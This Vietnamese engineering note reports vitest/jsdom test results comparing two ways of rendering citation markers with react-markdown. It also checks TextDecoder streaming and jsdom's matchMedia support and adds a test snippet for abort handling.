- Chạy `check-frontend/vt/src/cite.test.tsx` (RTL, jsdom): `splitCitationMarkers` viết đúng đặc tả dòng 162, render theo cách đọc tự nhiên của plan (mỗi phần `text` qua `<Markdown remarkPlugins={[remarkGfm]} rehypePlugins={[rehypeSanitize, rehypeHighlight]}>`, mỗi phần `cite` thành `<button>[n]</button>`), so với cách của spike (rehype plugin `rehypeCitations` đặt sau `rehypeSanitize`, trước `rehypeHighlight`, bỏ qua `code`/`pre`, `components.sup` thành nút).
- Kết quả theo cách của plan:
  - `final.answer` của F6 → 3 thẻ `<p>`, đoạn cuối chỉ có `"."`, đoạn thứ hai bắt đầu bằng `". Chuỗi rỗng…"`, hai nút `[1]` nằm giữa các khối.
  - `1. Bước một [s7]\n2. Bước hai [p2]` → `<ol><li>Bước một</li></ol><button>[1]</button><ol start="2"><li>Bước hai</li></ol><button>[2]</button>`.
  - `` Gọi `x[s7]` rồi xem [s7]. `` → `<p>Gọi \`x</p><button>[1]</button><p>\` rồi xem</p>…`: inline code mất định dạng, dấu backtick lộ ra thành chữ.
- Kết quả theo cách của spike: F6 → một `<p>`, hai nút `[1]` nằm trong dòng, chữ `[s7]` không còn, bấm nút thứ hai gọi `onCite(1)` (react-markdown 10.1.0 truyền `node` cho component nên đọc được `node.properties.dataCite`); danh sách → một `<ol>` với nút trong từng `<li>`; inline code giữ nguyên `<code>x[s7]</code>`. Hàm thuần `splitCitationMarkers` và test của nó ở dòng 169 vẫn dùng được, chỉ đổi chỗ gọi.

### Kiểm nhanh mục 1 và 16 — XÁC NHẬN
- Mục 1 (`check-frontend/vt/src/quick.test.ts`, Node 26 trong jsdom env): `new TextDecoder({ stream: true })` ném `RangeError: The "[object Object]" encoding is not supported`; `new TextDecoder('utf-8', { stream: true })` rồi `decode(chunk)` trên "Chuẩn hoá" cắt giữa chữ "ẩ" ra `Chu���n hoá`; `new TextDecoder('utf-8')` + `decode(chunk, { stream: true })` + `decode()` ra đúng `Chuẩn hoá`.
- Mục 16: trong môi trường jsdom của vitest với jsdom 31.1.0, `typeof window.matchMedia === 'function'`, `matchMedia('(min-width: 1px)')` trả `MediaQueryList` có `matches: true`, `addListener`, `addEventListener`; nguồn `check-frontend/vt/node_modules/jsdom/lib/jsdom/browser/Window.js:908`. Polyfill không cần.

### Thêm cho "Chỉ dẫn cho implementer"
```ts
// Task 2: test abort trong vitest/jsdom — không dùng toBeInstanceOf(DOMException)
await expect(streamMessage('s1', 'q', { signal: ac.signal, onEvent })).rejects.toMatchObject({ name: 'AbortError' });
// thêm một ca: cả F6 trong MỘT chunk, fetch giả có nghe signal — vẫn chỉ được nhận 'step'
```
